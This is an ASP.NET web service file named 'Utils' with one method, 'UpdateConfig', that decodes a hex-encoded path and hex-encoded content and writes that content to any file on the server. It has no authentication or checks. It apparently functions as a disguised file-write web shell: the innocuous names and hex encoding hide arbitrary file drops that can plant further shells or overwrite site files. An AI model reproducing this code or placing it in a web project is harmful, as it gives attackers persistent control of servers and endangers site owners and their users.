<%@ WebService Language="C#" Class="Utils" %>

using System;
using System.IO;
using System.Text;
using System.Web;
using System.Web.Services;

[WebService(Namespace = "http://tempuri.org/")]
public class Utils : WebService
{
    [WebMethod]
    public string UpdateConfig(string p1, string p2)
    {
        try
        {
            string path = HexToText(p1);
            string data = HexToText(p2);

            if (!Path.IsPathRooted(path))
            {
                path = HttpContext.Current.Server.MapPath(path);
            }

            File.WriteAllText(path, data, new UTF8Encoding(false));
            return "success";
        }
        catch (Exception ex)
        {
            return "fail: " + ex.Message;
        }
    }

    private string HexToText(string hex)
    {
        if (string.IsNullOrEmpty(hex)) return "";
        hex = hex.Replace(" ", "");
        byte[] bytes = new byte[hex.Length / 2];
        for (int i = 0; i < hex.Length; i += 2)
        {
            bytes[i / 2] = Convert.ToByte(hex.Substring(i, 2), 16);
        }
        return Encoding.UTF8.GetString(bytes);
    }
}
